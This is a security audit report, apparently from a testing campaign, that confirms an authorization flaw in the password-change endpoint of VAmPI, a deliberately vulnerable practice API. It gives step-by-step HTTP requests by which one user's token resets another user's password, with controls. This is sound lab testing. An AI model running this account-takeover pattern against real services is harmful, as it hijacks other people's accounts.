# H5 Independent Audit — BOLA on PUT /users/v1/{username}/password

**Hypothesis:** PUT /users/v1/{username}/password updates the password for the username in the path without checking that the authenticated caller owns that account (BOLA).

**Campaign:** vampi-20260803-151653  
**Gym:** vampi @ http://localhost:5300  
**Auditor method:** independent live reproduction with freshly registered accounts (no verifier evidence consulted)  
**Verdict:** audited-confirmed

## Success criterion (defined before the test)

If an authenticated user A can change user B’s password via
`PUT /users/v1/{B}/password` with A’s JWT, and B can then log in with the
attacker-chosen password (while B’s original password no longer works), the
BOLA is confirmed.

## Setup

Created two disposable accounts (not seed users):

| Role | Username | Original password |
|------|----------|-------------------|
| Attacker (A) | `auditA_1785770595` | `origPassA_1785770595` |
| Victim (B)   | `auditB_1785770595` | `origPassB_1785770595` |

Registration both returned `200` with `"status": "success"`.

## Steps and observations

### 1. Authenticate as A

```http
POST /users/v1/login
{"username":"auditA_1785770595","password":"origPassA_1785770595"}
```

Response: `200`, JWT issued (`auth_token` present; `sub` = `auditA_1785770595`).

### 2. Baseline — B’s original password works

```http
POST /users/v1/login
{"username":"auditB_1785770595","password":"origPassB_1785770595"}
```

Response: `200`, JWT issued for B. Confirms B’s account and original password are valid before the attack.

### 3. Cross-account password change (attack)

```http
PUT /users/v1/auditB_1785770595/password
Authorization: Bearer <A's JWT>
Content-Type: application/json

{"password":"hackedPassB_1785770595"}
```

**Response: HTTP 204 No Content** — password update accepted for B while authenticated only as A.

### 4. Prove password was changed to attacker value

```http
POST /users/v1/login
{"username":"auditB_1785770595","password":"hackedPassB_1785770595"}
```

**Response: HTTP 200**, `"Successfully logged in."`, JWT with `sub` = `auditB_1785770595`.

### 5. Prove original password no longer works

```http
POST /users/v1/login
{"username":"auditB_1785770595","password":"origPassB_1785770595"}
```

**Response:** `{"status":"fail","message":"Password is not correct for the given username."}`

### 6. Controls

| Control | Result |
|---------|--------|
| Unauthenticated PUT to same path | **401** `"No authorization token provided"` — endpoint requires auth, but does not bind resource to caller |
| A changes own password (`PUT .../auditA_.../password`) | **204**, then A login with new password **200** — same-account path works as expected |

## Conclusion

The endpoint authorizes *any* valid JWT, then updates whichever account is named in the path. There is no ownership (or admin-role) check tying the token subject to `{username}`. Independent live test meets the pre-declared success criterion: A fully took over B’s credentials.

**audit_status:** `audited-confirmed`
